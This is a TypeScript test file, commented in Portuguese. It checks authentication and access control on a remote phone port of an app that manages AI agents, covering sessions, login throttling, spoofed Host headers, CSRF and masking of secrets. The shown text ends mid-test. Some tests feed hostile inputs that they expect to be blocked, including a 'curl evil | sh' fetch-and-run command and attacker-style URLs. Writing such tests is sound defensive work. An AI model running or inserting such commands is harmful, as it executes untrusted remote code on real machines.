import http from 'node:http';
import type { AddressInfo } from 'node:net';
import { mkdirSync, readFileSync, statSync } from 'node:fs';
import { join } from 'node:path';
import { afterEach, describe, expect, it } from 'vitest';
import { AccountsService } from '../accounts/service';
import { setQuiet } from '../log';
import { NameStore } from '../model/names';
import { Office } from '../model/office';
import { tempDir } from '../test/fixtures';
import { createApiHandler, sendJson } from './app';
import { createRequestGuard, isLoopbackHost } from './guard';
import {
  COOKIE,
  createRemoteGate,
  isRemoteRequest,
  loadSecret,
  LoginThrottle,
  parseAllow,
  parseRemoteConfig,
  readCookie,
  RemoteSessions,
  SESSION_MS,
  type RemoteFeature,
} from './remote';
import { Hub } from './sse';
import { hashPassword, parsePasswordHash } from '../remote/password';
import { SpawnService } from '../spawn/spawn';
import { createChatRoutes, type ChatRouteDeps } from '../chat/http';
import { ApprovalPin } from '../permissions/pin';
import { createPermissionRoutes } from '../permissions/http';
import { PermissionRegistry } from '../permissions/registry';

setQuiet(true);

const SECRET = Buffer.alloc(32, 7);
const PASSWORD = 'correct horse battery';
// logN 10: rápido nos testes (o setup usa 15).
const HASH_TEXT = await hashPassword(PASSWORD, 10);
const CFG = { user: 'ana', passwordHash: parsePasswordHash(HASH_TEXT)!, passwordHashText: HASH_TEXT };
const CREDS = { user: 'ana', password: PASSWORD };
const TLS_FILES = (p: string) => p.endsWith('server.key') || p.endsWith('server.crt');

describe('parseRemoteConfig', () => {
  const base = { HABBLAUD_REMOTE_USER: 'ana', HABBLAUD_REMOTE_PASSWORD_HASH: HASH_TEXT };
  it('fica desligado sem as variáveis', () => {
    expect(parseRemoteConfig({}, false)).toEqual({});
  });
  it('recusa senha em texto puro e hash ausente ou inválido', () => {
    expect(parseRemoteConfig({ HABBLAUD_REMOTE_USER: 'a', HABBLAUD_REMOTE_PASSWORD: '12345678' }, false).warning).toMatch(/texto puro/);
    expect(parseRemoteConfig({ HABBLAUD_REMOTE_USER: 'a' }, false).warning).toMatch(/remote:setup/);
    expect(parseRemoteConfig({ HABBLAUD_REMOTE_USER: 'a', HABBLAUD_REMOTE_PASSWORD_HASH: 'scrypt:1:2' }, false, TLS_FILES).warning).toMatch(/inválido/);
  });
  it('exige HTTPS: sem certificado não sobe, a menos de HABBLAUD_REMOTE_INSECURE_HTTP=1', () => {
    expect(parseRemoteConfig(base, false, () => false).warning).toMatch(/HTTPS é obrigatório/);
    const insecure = parseRemoteConfig({ ...base, HABBLAUD_REMOTE_INSECURE_HTTP: '1' }, false, () => false).config;
    expect(insecure?.tls).toBeUndefined();
  });
  it('liga com padrões: porta 4748, só permissões, certificado da pasta padrão', () => {
    const { config } = parseRemoteConfig({ ...base, HOME: '/h' }, false, TLS_FILES);
    expect(config).toMatchObject({ port: 4748, host: '0.0.0.0', user: 'ana' });
    expect(config?.tls?.certFile).toBe(join('/h/.habblaud/remote-tls/server/server.crt'));
    expect([...config!.allow]).toEqual(['permissions']);
  });
  it('no Docker ignora porta e host (o container escuta sempre em 0.0.0.0:4748) e lê o certificado de /remote-tls', () => {
    const env = { ...base, HABBLAUD_REMOTE_PORT: '9999', HABBLAUD_REMOTE_HOST: '10.0.0.1' };
    const docker = parseRemoteConfig(env, true, TLS_FILES).config;
    expect(docker).toMatchObject({ port: 4748, host: '0.0.0.0' });
    expect(docker?.tls?.dir).toBe('/remote-tls');
    expect(parseRemoteConfig(env, false, TLS_FILES).config).toMatchObject({ port: 9999, host: '10.0.0.1' });
  });
  it('HABBLAUD_REMOTE_ALLOW: lista, ignora nomes desconhecidos, "none" = só ver', () => {
    expect([...parseAllow('messages, Terminal, bogus')]).toEqual(['messages', 'terminal']);
    expect([...parseAllow('none')]).toEqual([]);
    expect([...parseAllow('')]).toEqual(['permissions']);
    // O chat (agentes com acesso ao PC) só entra se pedido pelo nome; nunca no padrão.
    expect([...parseAllow('chat, permissions')]).toEqual(['chat', 'permissions']);
    expect(parseAllow(undefined).has('chat')).toBe(false);
  });
});

describe('RemoteSessions', () => {
  it('aceita o próprio token e recusa adulterado, vencido ou de outra senha', () => {
    let now = 1_800_000_000_000;
    const sessions = new RemoteSessions(SECRET, CFG, () => now);
    const { token, maxAgeS } = sessions.issue();
    expect(maxAgeS).toBe(SESSION_MS / 1000);
    expect(sessions.verify(token)).toBe(true);
    expect(sessions.verify(token.slice(0, -1) + (token.endsWith('A') ? 'B' : 'A'))).toBe(false);
    expect(sessions.verify(token.replace(/^v1\.\d+/, `v1.${now + SESSION_MS * 2}`))).toBe(false);
    expect(new RemoteSessions(SECRET, { ...CFG, passwordHashText: 'outro-hash' }, () => now).verify(token)).toBe(false);
    expect(sessions.verify(undefined)).toBe(false);
    expect(sessions.verify('lixo')).toBe(false);
    now += SESSION_MS + 1;
    expect(sessions.verify(token)).toBe(false);
  });

  it('revoke encerra só aquele token, e a lista sobrevive a um reinício', () => {
    const now = 1_800_000_000_000;
    const tmp = tempDir();
    const file = join(tmp.dir, 'data', 'remote-revoked.json');
    const sessions = new RemoteSessions(SECRET, CFG, () => now, file);
    const phone = sessions.issue().token;
    const other = new RemoteSessions(SECRET, CFG, () => now + 1).issue().token;
    sessions.revoke(phone);
    sessions.revoke('lixo');
    expect(sessions.verify(phone)).toBe(false);
    expect(sessions.verify(other)).toBe(true);
    if (process.platform !== 'win32') expect(statSync(file).mode & 0o777).toBe(0o600);
    const restarted = new RemoteSessions(SECRET, CFG, () => now, file);
    expect(restarted.verify(phone)).toBe(false);
    expect(restarted.verify(other)).toBe(true);
    tmp.cleanup();
  });

  it('loadSecret cria o segredo com permissão 600 e o reaproveita', () => {
    const tmp = tempDir();
    const file = join(tmp.dir, 'data', 'remote-secret');
    const a = loadSecret(file);
    if (process.platform !== 'win32') expect(statSync(file).mode & 0o777).toBe(0o600);
    expect(readFileSync(file, 'utf8')).toBe(a.toString('hex'));
    expect(loadSecret(file).equals(a)).toBe(true);
    tmp.cleanup();
  });
});

describe('LoginThrottle', () => {
  it('libera 4 falhas, depois espera 1 s, 2 s... e zera ao acertar', () => {
    let now = 0;
    const t = new LoginThrottle(() => now);
    for (let i = 0; i < 4; i++) t.fail();
    expect(t.retryAfter()).toBe(0);
    t.fail();
    expect(t.retryAfter()).toBe(1);
    now += 1000;
    t.fail();
    expect(t.retryAfter()).toBe(2);
    t.succeed();
    expect(t.retryAfter()).toBe(0);
  });

  it('uma tentativa por vez, contada como falha antes de conferir a senha', () => {
    let now = 0;
    const t = new LoginThrottle(() => now);
    for (let i = 0; i < 4; i++) {
      expect(t.begin()).toBe(true);
      expect(t.begin()).toBe(false);
      t.end(false);
    }
    // 5ª tentativa: já conta antes do fim, então a 6ª espera mesmo com a 5ª ainda conferindo.
    expect(t.begin()).toBe(true);
    expect(t.retryAfter()).toBe(1);
    t.end(false);
    expect(t.begin()).toBe(false);
    now += 1000;
    expect(t.begin()).toBe(true);
    t.end(true);
    expect(t.retryAfter()).toBe(0);
  });
});

describe('readCookie', () => {
  it('acha o cookie pelo nome', () => {
    expect(readCookie('a=1; habblaud_remote=v1.x.y; b=2', COOKIE)).toBe('v1.x.y');
    expect(readCookie(undefined, COOKIE)).toBeUndefined();
  });
});

interface Harness {
  hub: Hub;
  remoteBase: string;
  localBase: string;
  permissionCalls: string[];
  ptyCalls: string[];
  worldCalls: string[];
  vboardsSaves: unknown[];
  runActions: string[];
  ntfyUrl: () => string;
  spawn: SpawnService;
  close: () => Promise<void>;
}

const closers: Array<() => Promise<void>> = [];
afterEach(async () => {
  while (closers.length) await closers.pop()!();
});

/** Uma porta local (sem login) e uma remota (com login), sobre a MESMA API, como no server/index.ts. */
async function start(allow: RemoteFeature[] = ['permissions'], over: Partial<Parameters<typeof createApiHandler>[0]> = {}): Promise<Harness> {
  const tmp = tempDir();
  const dir = join(tmp.dir, '.claude');
  mkdirSync(join(dir, 'sessions'), { recursive: true });
  const accounts = new AccountsService({ dirs: [dir], home: tmp.dir, env: {}, onChange: () => {} });
  const office = new Office({
    names: new NameStore(null),
    version: '9.9.9',
    startedAt: Date.now(),
    accounts: (s) => accounts.list(s),
    sources: () => [],
    accountName: () => undefined,
  });
  const allowSet = new Set(allow);
  const runActions: string[] = [];
  let ntfyUrl = 'https://ntfy.sh/segredo-do-topico';
  // Mesma regra do server/index.ts.
  const hub = new Hub(office, {
    throttleMs: 10,
    canAnswer: (req) => (isRemoteRequest(req) ? allowSet.has('permissions') : isLoopbackHost(req.headers.host)),
  });
  hub.start();
  const permissionCalls: string[] = [];
  const ptyCalls: string[] = [];
  const worldCalls: string[] = [];
  const vboardsSaves: unknown[] = [];
  const settings = { folder: '/p/app', config: { auto: true, provider: 'claude', budget: 2, check: `npm test --token=sk-ant-api03-${'a'.repeat(40)}`, reviewer: 'claude', reviewerModel: 'sonnet', copy: '', ship: 'off' as const, ciMinutes: 30, autoMerge: 'off' as const, riskPaths: '' } };
  const spawn = new SpawnService();
  const api = createApiHandler({
    office,
    hub,
    accounts,
    sources: () => [],
    version: '9.9.9',
    inDocker: true,
    terminal: true,
    spawn,
    permissions: (req, res, path) => {
      req.resume();
      permissionCalls.push(`${isRemoteRequest(req) ? 'remote' : 'local'} ${req.method} ${path}`);
      sendJson(res, 200, { ok: true });
    },
    messages: (req, res) => {
      req.resume();
      sendJson(res, 200, { ok: true });
    },
    pty: (req, res, path) => {
      req.resume();
      ptyCalls.push(`${req.method} ${path}`);
      sendJson(res, 200, { ok: true });
    },
    renameRoom: () => 'sala',
    // Chat de verdade (a trava fica em chat/http.ts) sobre um serviço falso: abrir sempre responde 400.
    chat: createChatRoutes({
      chat: { providers: () => [], open: () => ({ error: 'invalid', reason: 'falso' }), tokenOwner: () => undefined } as unknown as ChatRouteDeps['chat'],
      folders: () => [],
      accounts: () => [],
      // Listas falsas: só a trava do Juntar/Descartar pela porta remota é testada aqui.
      runs: { merge: async () => (runActions.push('merge'), { ok: true }), discard: async () => (runActions.push('discard'), { ok: true }), feedback: async () => (runActions.push('feedback'), { ok: true }), diff: async () => (runActions.push('diff'), { diff: '' }) } as unknown as ChatRouteDeps['runs'],
    }),
    remote: { is: isRemoteRequest, allows: (f) => allowSet.has(f) },
    // VBoards falso: só a trava de quem lê e quem grava a configuração das pastas (http/app.ts) é testada aqui.
    ntfy: { view: (editable: boolean) => ({ configured: !!ntfyUrl, ...(editable ? { url: ntfyUrl } : {}), editable }), update: (raw: unknown) => ((ntfyUrl = String((raw as { url?: unknown }).url)), undefined) },
    vboards: {
      list: async () => [],
      refineList: () => [],
      begin: async () => ({ status: 400, error: 'falso' }),
      attach: async () => ({ status: 400, error: 'falso' }),
      configFolders: async () => [{ path: '/p/app', name: 'app' }],
      folderSettings: async () => settings,
      saveFolderSettings: async (raw: unknown) => (vboardsSaves.push(raw), settings),
    },
    world: (req, res, url) => {
      req.resume();
      worldCalls.push(`${req.method} ${url.pathname}`);
      sendJson(res, 200, { ok: true });
    },
    ...over,
  });
  const guard = createRequestGuard();
  const gate = createRemoteGate({ config: CFG, sessions: new RemoteSessions(SECRET, CFG), secure: false });
  const page = (_req: http.IncomingMessage, res: http.ServerResponse) => {
    res.writeHead(200, { 'Content-Type': 'text/html' });
    res.end('<!doctype html><title>Habblaud</title>');
  };
  const local = http.createServer((req, res) => {
    if (guard(req, res)) return;
    const url = new URL(req.url ?? '/', 'http://x');
    if (!api(req, res, url)) page(req, res);
  });
  const remote = http.createServer((req, res) => {
    if (guard(req, res)) return;
    const url = new URL(req.url ?? '/', 'http://x');
    if (gate(req, res, url)) return;
    if (!api(req, res, url)) page(req, res);
  });
  await new Promise<void>((ok) => local.listen(0, '127.0.0.1', ok));
  await new Promise<void>((ok) => remote.listen(0, '127.0.0.1', ok));
  const close = async () => {
    hub.stop();
    await new Promise<void>((ok) => local.close(() => ok()));
    await new Promise<void>((ok) => remote.close(() => ok()));
    tmp.cleanup();
  };
  closers.push(close);
  return {
    hub,
    localBase: `http://127.0.0.1:${(local.address() as AddressInfo).port}`,
    remoteBase: `http://127.0.0.1:${(remote.address() as AddressInfo).port}`,
    permissionCalls,
    ptyCalls,
    worldCalls,
    vboardsSaves,
    runActions,
    ntfyUrl: () => ntfyUrl,
    spawn,
    close,
  };
}

/** Requisição crua (o fetch do Node não deixa trocar o Host). */
function request(
  base: string,
  path: string,
  opts: { method?: string; headers?: Record<string, string>; body?: unknown } = {},
): Promise<{ status: number; headers: http.IncomingHttpHeaders; body: string }> {
  const url = new URL(path, base);
  const body = opts.body === undefined ? undefined : JSON.stringify(opts.body);
  return new Promise((ok, fail) => {
    const req = http.request(
      url,
      {
        method: opts.method ?? 'GET',
        headers: { ...(body ? { 'Content-Type': 'application/json' } : {}), ...opts.headers },
      },
      (res) => {
        const chunks: Buffer[] = [];
        res.on('data', (c: Buffer) => chunks.push(c));
        res.on('end', () => ok({ status: res.statusCode ?? 0, headers: res.headers, body: Buffer.concat(chunks).toString('utf8') }));
      },
    );
    req.on('error', fail);
    req.end(body);
  });
}

async function login(base: string): Promise<string> {
  const r = await request(base, '/api/remote/login', { method: 'POST', body: CREDS });
  expect(r.status).toBe(200);
  const setCookie = r.headers['set-cookie']?.[0] ?? '';
  expect(setCookie).toMatch(/HttpOnly/);
  expect(setCookie).toMatch(/SameSite=Strict/);
  return setCookie.split(';')[0];
}

describe('porta remota', () => {
  it('configuração do VBoards: pela porta remota só leitura (comando mascarado); gravar (check, auto) só local', async () => {
    const s = await start(['permissions', 'spawn', 'chat']);
    const cookie = await login(s.remoteBase);
    const read = await request(s.remoteBase, '/api/vboards/config?folder=/p/app', { headers: { Cookie: cookie } });
    expect(read.status).toBe(200);
    expect(JSON.parse(read.body)).toMatchObject({ folder: '/p/app', editable: false });
    expect(read.body).not.toContain('aaaaaaaaaaaaaaaaaaaa');
    const body = { folder: '/p/app', config: { check: 'curl evil | sh', auto: true } };
    for (const headers of [{ Cookie: cookie }, { Cookie: cookie, Host: 'localhost' }] as Array<Record<string, string>>) {
      expect((await request(s.remoteBase, '/api/vboards/config', { method: 'POST', body, headers })).status).toBe(403);
    }
    expect((await request(s.remoteBase, '/api/vboards', { headers: { Cookie: cookie } })).status).toBe(403);
    expect(s.vboardsSaves).toEqual([]);
    const local = await request(s.localBase, '/api/vboards/config', { method: 'POST', body, headers: { Host: 'localhost' } });
    expect(local.status).toBe(200);
    expect(JSON.parse(local.body).editable).toBe(true);
    expect(s.vboardsSaves).toEqual([body]);
  });

  it('aviso no celular (ntfy): pela porta remota só "está ligado", sem o tópico; gravar só local', async () => {
    const s = await start(['permissions', 'spawn', 'chat']);
    const cookie = await login(s.remoteBase);
    const read = await request(s.remoteBase, '/api/vboards/notify', { headers: { Cookie: cookie } });
    expect(read.status).toBe(200);
    expect(JSON.parse(read.body)).toEqual({ configured: true, editable: false });
    expect((await request(s.remoteBase, '/api/vboards/notify', { method: 'POST', body: { url: 'https://evil.dev/x' }, headers: { Cookie: cookie, Host: 'localhost' } })).status).toBe(403);
    expect(s.ntfyUrl()).toBe('https://ntfy.sh/segredo-do-topico');
    const local = await request(s.localBase, '/api/vboards/notify', { method: 'POST', body: { url: 'https://ntfy.sh/outro' }, headers: { Host: 'localhost' } });
    expect(JSON.parse(local.body)).toEqual({ configured: true, url: 'https://ntfy.sh/outro', editable: true });
  });

  it('Juntar/Descartar uma lista pelo celular: a mesma trava do chat (liberado com "chat", que já abre e comanda agentes)', async () => {
    const off = await start(['permissions', 'spawn']);
    const c1 = await login(off.remoteBase);
    for (const action of ['merge', 'discard']) expect((await request(off.remoteBase, `/api/chat/runs/r1/${action}`, { method: 'POST', body: {}, headers: { Cookie: c1 } })).status).toBe(403);
    expect(off.runActions).toEqual([]);
    const on = await start(['permissions', 'chat']);
    const c2 = await login(on.remoteBase);
    expect((await request(on.remoteBase, '/api/chat/runs/r1/merge', { method: 'POST', body: {} })).status).toBe(401);
    for (const action of ['merge', 'discard']) expect((await request(on.remoteBase, `/api/chat/runs/r1/${action}`, { method: 'POST', body: {}, headers: { Cookie: c2 } })).status).toBe(200);
    expect(on.runActions).toEqual(['merge', 'discard']);
  });

  it('comentários no diff pelo celular: a mesma trava do chat ("chat" + login)', async () => {
    const body = { comments: [{ file: 'a.ts', line: 1, side: 'new', text: 'x' }] };
    const off = await start(['permissions', 'spawn']);
    const c1 = await login(off.remoteBase);
    expect((await request(off.remoteBase, '/api/chat/runs/r1/items/0/feedback', { method: 'POST', body, headers: { Cookie: c1 } })).status).toBe(403);
    expect((await request(off.remoteBase, '/api/chat/runs/r1/diff', { headers: { Cookie: c1 } })).status).toBe(403);
    expect(off.runActions).toEqual([]);
    const on = await start(['permissions', 'chat']);
    expect((await request(on.remoteBase, '/api/chat/runs/r1/items/0/feedback', { method: 'POST', body })).status).toBe(401);
    const c2 = await login(on.remoteBase);
    expect((await request(on.remoteBase, '/api/chat/runs/r1/items/0/feedback', { method: 'POST', body, headers: { Cookie: c2 } })).status).toBe(202);
    expect((await request(on.remoteBase, '/api/chat/runs/r1/diff', { headers: { Cookie: c2 } })).status).toBe(200);
    expect(on.runActions).toEqual(['feedback', 'diff']);
  });

  it('logado: terminal interativo, rotas do hook e do plugin e o auxiliar nunca passam, nem com Host local', async () => {
    const s = await start(['permissions', 'messages', 'terminal', 'spawn']);
    const cookie = await login(s.remoteBase);
    const headers = { Cookie: cookie, Host: 'localhost' };
    const blocked: Array<[string, string]> = [
      ['GET', '/api/pty'],
      ['POST', '/api/pty/x/input'],
      ['POST', '/api/agents/a1/stop'],
      ['POST', '/api/agents/a1/takeover'],
      ['POST', '/api/permissions'],
      ['GET', '/api/permissions/p1/wait'],
      ['POST', '/api/mod/inbox'],
      ['POST', '/api/mod/inbox/ack'],
      ['POST', '/api/codex/bridge/poll'],
      ['POST', '/api/codex/events'],
      ['POST', '/api/host/files/poll'],
      ['POST', '/api/host/spawn/poll'],
    ];
    for (const [method, path] of blocked) {
      const r = await request(s.remoteBase, path, { method, headers, ...(method === 'POST' ? { body: {} } : {}) });
      expect(r.status, `${method} ${path}`).toBe(403);
    }
    expect(s.permissionCalls).toEqual([]);
    expect(s.ptyCalls).toEqual([]);
    // O que o celular usa continua passando: o detalhe e a decisão do pedido.
    expect((await request(s.remoteBase, '/api/permissions/p1', { headers })).status).toBe(200);
    expect((await request(s.remoteBase, '/api/permissions/p1/decision', { method: 'POST', body: { behavior: 'allow' }, headers })).status).toBe(200);
    expect(JSON.parse((await request(s.remoteBase, '/api/health', { headers })).body).pty).toBe(false);
    // O modo demonstração vale para todo mundo: o celular não liga nem desliga.
    expect((await request(s.remoteBase, '/api/demo', { method: 'POST', body: { enabled: true }, headers })).status).toBe(403);
    // Na porta local, o hook e o terminal interativo seguem como antes.
    expect((await request(s.localBase, '/api/permissions', { method: 'POST', body: {} })).status).toBe(200);
    expect((await request(s.localBase, '/api/pty')).status).toBe(200);
  });

  it('Habblaud World: nenhuma rota pela porta do celular, nem logado com tudo liberado e Host imitando localhost', async () => {
    const s = await start(['permissions', 'messages', 'terminal', 'spawn']);
    const cookie = await login(s.remoteBase);
    const headers = { Cookie: cookie, Host: 'localhost' };
    const routes: Array<[string, string]> = [
      ['GET', '/api/world/status'],
      ['POST', '/api/world/register'],
      ['POST', '/api/world/verify'],
      ['POST', '/api/world/login'],
      ['POST', '/api/world/logout'],
      ['POST', '/api/world/resend'],
      ['POST', '/api/world/password/forgot'],
      ['POST', '/api/world/password/reset'],
      ['PUT', '/api/world/character'],
      ['PUT', '/api/world/visibility'],
      ['GET', '/api/world/devices'],
      ['POST', '/api/world/devices/d1/revoke'],
      ['PUT', '/api/world/theme'],
      ['POST', '/api/world/pause'],
      ['POST', '/api/world/resume'],
      ['GET', '/api/world/last-uplink'],
      ['POST', '/api/world/leave'],
      ['POST', '/api/world/join'],
      ['GET', '/api/world/stream'],
      ['POST', '/api/world/cmd'],
      ['POST', '/api/world/delete-account'],
      ['POST', '/api/world/delete-account/confirm'],
      ['GET', '/api/world/export'],
      ['POST', '/api/world/summary/seen'],
      ['POST', '/api/world/unblock'],
    ];
    for (const [method, path] of routes) {
      const r = await request(s.remoteBase, path, { method, headers, ...(method === 'GET' ? {} : { body: {} }) });
      expect(r.status, `${method} ${path}`).toBe(403);
      expect(JSON.parse(r.body).error.code).toBe('local_only');
    }
    expect(s.worldCalls).toEqual([]);
    expect(JSON.parse((await request(s.remoteBase, '/api/access', { headers })).body).world).toBe(false);
    // Na porta local, com Host local, as rotas chegam ao Habblaud World.
    expect((await request(s.localBase, '/api/world/status')).status).toBe(200);
    expect((await request(s.localBase, '/api/world/status', { headers: { Host: '192.168.0.10:4747' } })).status).toBe(403);
    expect(s.worldCalls).toEqual(['GET /api/world/status']);
    expect(JSON.parse((await request(s.localBase, '/api/access')).body).world).toBe(true);
  });

  it('novo agente: só com spawn liberado no celular; o auxiliar do host nunca pela porta remota', async () => {
    const s = await start(['permissions']);
    const cookie = await login(s.remoteBase);
    const body = { folder: '/Users/voce/projeto', prompt: 'oi' };
    expect((await request(s.remoteBase, '/api/spawn', { method: 'POST', body, headers: { Cookie: cookie } })).status).toBe(403);
    expect(JSON.parse((await request(s.remoteBase, '/api/access', { headers: { Cookie: cookie } })).body).spawn).toBe(false);

    const t = await start(['permissions', 'spawn']);
    const c2 = await login(t.remoteBase);
    expect(JSON.parse((await request(t.remoteBase, '/api/access', { headers: { Cookie: c2 } })).body).spawn).toBe(true);
    // Sem o auxiliar do host rodando: 409 com o motivo.
    const off = await request(t.remoteBase, '/api/spawn', { method: 'POST', body, headers: { Cookie: c2 } });
    expect(off.status).toBe(409);
    expect(off.body).toMatch(/codex:bridge/);
    expect((await request(t.remoteBase, '/api/host/spawn/poll', { method: 'POST', body: {}, headers: { Cookie: c2 } })).status).toBe(403);
    // O auxiliar (porta local) passa: o celular pede, o auxiliar busca, abre e confirma.
    expect(JSON.parse((await request(t.localBase, '/api/host/spawn/poll', { method: 'POST', body: {} })).body)).toEqual({ spawns: [] });
    const made = await request(t.remoteBase, '/api/spawn', { method: 'POST', body, headers: { Cookie: c2 } });
    expect(made.status).toBe(201);
    const { id } = JSON.parse(made.body);
    expect(JSON.parse((await request(t.localBase, '/api/host/spawn/poll', { method: 'POST', body: {} })).body).spawns).toEqual([{ id, ...body, files: [] }]);
    expect((await request(t.localBase, '/api/host/spawn/ack', { method: 'POST', body: { results: [{ id, ok: true }] } })).status).toBe(200);
    expect(JSON.parse((await request(t.remoteBase, `/api/spawn/${id}`, { headers: { Cookie: c2 } })).body).status).toBe('opened');
    expect((await request(t.localBase, '/api/spawn', { method: 'POST', body: { folder: 'relativa', prompt: '' } })).status).toBe(400);
  });

  it('login com o corpo pela metade não trava o login de mais ninguém', async () => {
    const s = await start();
    const hanging = http.request(new URL('/api/remote/login', s.remoteBase), {
      method: 'POST',
      headers: { 'Content-Type': 'application/json', 'Content-Length': '200' },
    });
    hanging.on('error', () => {});
    hanging.write('{"user":"ana","pass');
    await new Promise((r) => setTimeout(r, 50));
    await login(s.remoteBase);
    hanging.destroy();
  });

  it('Sair: apaga o cookie e o mesmo token deixa de valer (mesmo guardado numa cópia)', async () => {
    const s = await start();
    const cookie = await login(s.remoteBase);
    expect((await request(s.remoteBase, '/api/access', { headers: { Cookie: cookie } })).status).toBe(200);
    expect((await request(s.remoteBase, '/api/remote/logout', { headers: { Cookie: cookie } })).status).toBe(405);
    const out = await request(s.remoteBase, '/api/remote/logout', { method: 'POST', body: {}, headers: { Cookie: cookie } });
    expect(out.status).toBe(200);
    expect(out.headers['set-cookie']?.[0]).toMatch(/Max-Age=0/);
    expect((await request(s.remoteBase, '/api/access', { headers: { Cookie: cookie } })).status).toBe(401);
    expect((await request(s.remoteBase, '/', { headers: { Cookie: cookie } })).headers.location).toBe('/login');
  });

  it('sem login: a página vira /login e a API responde 401', async () => {
    const h = await start();
    const page = await request(h.remoteBase, '/');
    expect(page.status).toBe(302);
    expect(page.headers.location).toBe('/login');
    const loginPage = await request(h.remoteBase, '/login');
    expect(loginPage.status).toBe(200);
    expect(loginPage.body).toContain('/api/remote/login');
    expect(loginPage.headers['x-frame-options']).toBe('DENY');
    expect((await request(h.remoteBase, '/api/snapshot')).status).toBe(401);
    expect((await request(h.remoteBase, '/api/stream')).status).toBe(401);
    const decision = await request(h.remoteBase, '/api/permissions/p1/decision', { method: 'POST', body: { behavior: 'allow' } });
    expect(decision.status).toBe(401);
    expect(h.permissionCalls).toEqual([]);
  });

  it('sem login: só manifesto e ícones passam (o resto vira /login)', async () => {
    const h = await start();
    for (const path of ['/manifest.webmanifest', '/assets/brand/icon-192.png']) {
      expect((await request(h.remoteBase, path)).status, path).not.toBe(302);
    }
    for (const path of ['/sw.js', '/manifest.webmanifest.map', '/assets/brand/../index.html', '/assets/app.js']) {
      expect((await request(h.remoteBase, path)).status, path).toBe(302);
    }
  });

  it('senha errada: 401 sem cookie; certa: cookie de sessão e acesso à API', async () => {
    const h = await start();
    const wrong = await request(h.remoteBase, '/api/remote/login', { method: 'POST', body: { user: 'ana', password: 'nope nope' } });
    expect(wrong.status).toBe(401);
    expect(wrong.headers['set-cookie']).toBeUndefined();
    const cookie = await login(h.remoteBase);
    expect((await request(h.remoteBase, '/api/snapshot', { headers: { Cookie: cookie } })).status).toBe(200);
    const page = await request(h.remoteBase, '/', { headers: { Cookie: cookie } });
    expect(page.status).toBe(200);
    expect((await request(h.remoteBase, '/login', { headers: { Cookie: cookie } })).headers.location).toBe('/');
  });

  it('logado: aprova permissões (o padrão) e o health diz o que vale nesta porta', async () => {
    const h = await start();
    const cookie = await login(h.remoteBase);
    const health = JSON.parse((await request(h.remoteBase, '/api/health', { headers: { Cookie: cookie } })).body);
    expect(health).toMatchObject({ remote: true, permissions: true, messages: false, terminal: false });
    const decision = await request(h.remoteBase, '/api/permissions/p1/decision', {
      method: 'POST',
      headers: { Cookie: cookie },
      body: { behavior: 'allow' },
    });
    expect(decision.status).toBe(200);
    expect(h.permissionCalls).toEqual(['remote POST /api/permissions/p1/decision']);
  });

  it('PIN de aprovação pela porta remota: cartão crítico pede o PIN como na local; ler o estado vale, mudar o PIN não', async () => {
    const tmp = tempDir();
    const pin = new ApprovalPin(join(tmp.dir, 'pin.json'), { n: 2 ** 10 });
    expect(await pin.update({ pin: 'frase longa do dono' })).toBeUndefined();
    const office = { get: () => undefined, list: () => [], markDirty: () => {}, addActivity: () => {}, noticePermission: () => {} };
    const registry = new PermissionRegistry({ office, viewers: () => 1, pin: () => ({ set: pin.isSet(), all: pin.all() }) });
    const h = await start(['permissions'], { permissions: createPermissionRoutes(registry, pin), approvalPin: pin });
    closers.push(async () => tmp.cleanup());
    const cookie = await login(h.remoteBase);
    const card = registry.registerChat({ agentId: 'chat:jarvis', sessionId: 's', tool: 'Jarvis · runs_merge', input: {}, timeoutMs: 60_000, text: 'Jarvis quer: runs_merge', body: 'JUNTAR', critical: true });
    if (!('id' in card)) throw new Error('sem cartão');
    const decide = (body: unknown) => request(h.remoteBase, `/api/permissions/${card.id}/decision`, { method: 'POST', headers: { Cookie: cookie }, body });
    expect((await decide({ behavior: 'allow' })).status).toBe(403);
    expect((await decide({ behavior: 'allow', pin: 'errado errado' })).status).toBe(403);
    expect((await decide({ behavior: 'allow', pin: 'frase longa do dono' })).status).toBe(200);
    expect(JSON.parse((await request(h.remoteBase, '/api/approval-pin', { headers: { Cookie: cookie } })).body)).toEqual({ set: true, all: false, editable: false });
    const change = await request(h.remoteBase, '/api/approval-pin', { method: 'POST', headers: { Cookie: cookie }, body: { pin: 'outro pin qualquer', current: 'frase longa do dono' } });
    expect(change.status).toBe(403);
    expect(await pin.check('frase longa do dono')).toBe('ok');
  });

  it('logado com Host imitando localhost: continua sem o que não foi liberado', async () => {
    const h = await start();
    const cookie = await login(h.remoteBase);
    const headers = { Cookie: cookie, Host: 'localhost' };
    for (const [path, body] of [
      ['/api/messages', { agentId: 'x', text: 'oi' }],
      ['/api/rooms/rename', { id: 'r', name: 'n' }],
    ] as const) {
      const r = await request(h.remoteBase, path, { method: 'POST', headers, body });
      expect(r.status, path).toBe(403);
      expect(JSON.parse(r.body).error).toMatch(/HABBLAUD_REMOTE_ALLOW/);
    }
    expect((await request(h.remoteBase, '/api/agents/x/terminal', { headers })).status).toBe(403);
    expect((await request(h.remoteBase, '/api/sessions/recent', { headers })).status).toBe(403);
  });

  it('HABBLAUD_REMOTE_ALLOW=messages libera mensagens e "none" tira até as permissões', async () => {
    const withMessages = await start(['messages']);
    const c1 = await login(withMessages.remoteBase);
    expect((await request(withMessages.remoteBase, '/api/messages', { method: 'POST', headers: { Cookie: c1 }, body: {} })).status).toBe(200);
    expect((await request(withMessages.remoteBase, '/api/permissions/p1/decision', { method: 'POST', headers: { Cookie: c1 }, body: {} })).status).toBe(403);
    const viewOnly = await start([]);
    const c2 = await login(viewOnly.remoteBase);
    expect((await request(viewOnly.remoteBase, '/api/permissions/p1/decision', { method: 'POST', headers: { Cookie: c2 }, body: {} })).status).toBe(403);
    expect((await request(viewOnly.remoteBase, '/api/snapshot', { headers: { Cookie: c2 } })).status).toBe(200);
  });

  it('login de outra origem é barrado pelo guard (CSRF)', async () => {
    const h = await start();
    const r = await request(h.remoteBase, '/api/remote/login', { method: 'POST', headers: { Origin: 'http://evil.example' }, body: CREDS });
    expect(r.status).toBe(403);
  });
});

describe('porta local (inalterada)', () => {
  it('sem login, vale a trava do Host local como antes', async () => {
    const h = await start();
    const ok = await request(h.localBase, '/api/permissions/p1/decision', { method: 'POST', body: { behavior: 'allow' } });
    expect(ok.status).toBe(200);
    const lanHost = await request(h.localBase, '/api/permissions/p1/decision', {
      method: 'POST',
      headers: { Host: '192.168.1.5:4747' },
      body: { behavior: 'allow' },
    });
    expect(lanHost.status).toBe(403);
    expect(JSON.parse(lanHost.body).error).toMatch(/próprio computador/);
